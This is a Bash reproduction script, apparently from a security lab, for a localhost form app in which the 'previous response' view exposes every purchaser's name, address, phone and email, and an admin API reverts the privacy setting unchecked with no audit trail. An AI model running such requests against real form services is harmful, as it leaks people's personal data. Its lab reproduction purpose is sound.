#!/usr/bin/env bash
# main（脆弱性のある構成）で、送信後の「前の回答を表示」から他の購入者の申込情報が見えることを再現する。
# 期待どおりに再現できなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21780}"
BASE_URL="http://127.0.0.1:${PORT}"
FORM="demo-towel"
SERVICE_ID="jusnity-form-previous-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
RUN_TAG="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  # ready ではサービス識別子だけを見る（solution に当てたときに、攻撃が防がれた所で落ちるようにするため）
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"
fi

audit_count() {
  docker compose exec -T db psql -U postgres -d demo_forms -t -A -c "SELECT count(*) FROM lab_audit_events;"
}
pre_audit="$(audit_count)"
[[ "$pre_audit" =~ ^[0-9]+$ ]] || fail "could not read lab_audit_events count (got '${pre_audit}')"

# 架空の購入者 A・B が申し込む（目印は実行のたびに変える）
submit() {
  local label="$1" phone="$2" body code
  body="{\"full_name\":\"検査 回答者${label}-${RUN_TAG}\",\"kana\":\"ケンサ カイトウシャ\",\"address\":\"東京都サンプル区検査町${label}\",\"phone\":\"${phone}\",\"email\":\"probe-${label}-${RUN_TAG}@example.invalid\",\"quantity\":1,\"comment\":\"目印${label}-${RUN_TAG}\"}"
  code="$(curl -sS -o "$TMP_DIR/submit_${label}.json" -w '%{http_code}' -m 5 -c "$TMP_DIR/jar_${label}.txt" \
    -H 'Content-Type: application/json' --data "$body" "${BASE_URL}/forms/${FORM}/responses")"
  [[ "$code" == "201" ]] || fail "submit ${label} expected 201, got ${code}"
  grep -q 'lab_receipt' "$TMP_DIR/jar_${label}.txt" || fail "submit ${label} did not set the receipt cookie"
}
submit a 090-0000-0091
submit b 090-0000-0092

echo "=== [1] Previous-response view exposes other purchasers' applications ==="
code_anon="$(curl -sS -o "$TMP_DIR/prev_anon.html" -w '%{http_code}' -m 5 "${BASE_URL}/forms/${FORM}/previous")"
code_b="$(curl -sS -o "$TMP_DIR/prev_b.html" -w '%{http_code}' -m 5 -b "$TMP_DIR/jar_b.txt" "${BASE_URL}/forms/${FORM}/previous")"
[[ "$code_anon" == "200" ]] || fail "expected 200 for previous view without receipt on vulnerable main, got ${code_anon}"
[[ "$code_b" == "200" ]] || fail "expected 200 for purchaser B previous view, got ${code_b}"

python3 - "$TMP_DIR/prev_anon.html" "$TMP_DIR/prev_b.html" "$RUN_TAG" <<'PY'
import pathlib, sys

anon = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
as_b = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
tag = sys.argv[3]

seed_markers = ["山田 太郎", "taro.yamada@example.invalid", "090-0000-0001", "東京都サンプル区六丁目6-6"]
a_markers = [f"検査 回答者a-{tag}", f"probe-a-{tag}@example.invalid", f"目印a-{tag}"]
b_markers = [f"検査 回答者b-{tag}", f"probe-b-{tag}@example.invalid"]

for label, page in (("without receipt", anon), ("as purchaser B", as_b)):
    missing = [m for m in seed_markers + a_markers + b_markers if m not in page]
    if missing:
        sys.exit(f"FAIL: previous view ({label}) did not show other purchasers' data: missing {missing}")
    rows = page.count("class='response-row'")
    if rows < 8:
        sys.exit(f"FAIL: previous view ({label}) expected >= 8 rows (6 seeded + A + B), got {rows}")

b_rows = as_b.count("class='response-row'")
print(f"REPRODUCED [1]: purchaser B's previous view showed {b_rows} applications "
      "including purchaser A and the 6 seeded purchasers (address, name, phone, email, comment); no receipt was needed either.")
PY

echo "=== [2] Form setting shows every response to respondents ==="
code="$(curl -sS -o "$TMP_DIR/admin_get.json" -w '%{http_code}' -m 5 -H 'Authorization: Bearer tok_admin_demo' "${BASE_URL}/admin/api/forms/${FORM}")"
[[ "$code" == "200" ]] || fail "admin settings GET expected 200, got ${code}"
python3 - "$TMP_DIR/admin_get.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("respondent_view_scope") != "all_responses" or d.get("collects_personal_data") is not True:
    sys.exit(f"FAIL: expected all_responses on a personal-data form, got {d}")
print("REPRODUCED [2]: form 'demo-towel' collects personal data and its respondent_view_scope is all_responses.")
PY

echo "=== [3] Settings change accepts all_responses on a personal-data form ==="
body='{"respondent_view_scope":"own_response"}'
code="$(curl -sS -o "$TMP_DIR/put_own.json" -w '%{http_code}' -m 5 -X PUT -H 'Authorization: Bearer tok_admin_demo' \
  -H 'Content-Type: application/json' --data "$body" "${BASE_URL}/admin/api/forms/${FORM}/settings")"
[[ "$code" == "200" ]] || fail "PUT own_response expected 200, got ${code}"
body='{"respondent_view_scope":"all_responses"}'
code="$(curl -sS -o "$TMP_DIR/put_all.json" -w '%{http_code}' -m 5 -X PUT -H 'Authorization: Bearer tok_admin_demo' \
  -H 'Content-Type: application/json' --data "$body" "${BASE_URL}/admin/api/forms/${FORM}/settings")"
[[ "$code" == "200" ]] || fail "PUT all_responses expected 200 on vulnerable main, got ${code}"
python3 - "$TMP_DIR/put_all.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("respondent_view_scope") != "all_responses":
    sys.exit(f"FAIL: expected the setting to become all_responses, got {d}")
print("REPRODUCED [3]: the admin API switched the personal-data form back to all_responses without any check.")
PY

echo "=== [4] No audit trail for previous views or setting changes ==="
post_audit="$(audit_count)"
[[ "$post_audit" =~ ^[0-9]+$ ]] || fail "could not read lab_audit_events count (got '${post_audit}')"
if [[ "$post_audit" != "$pre_audit" ]]; then
  fail "expected no new audit events on vulnerable main (pre=${pre_audit}, post=${post_audit})"
fi
echo "REPRODUCED [4]: 2 previous views and 2 setting changes left 0 new rows in lab_audit_events."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
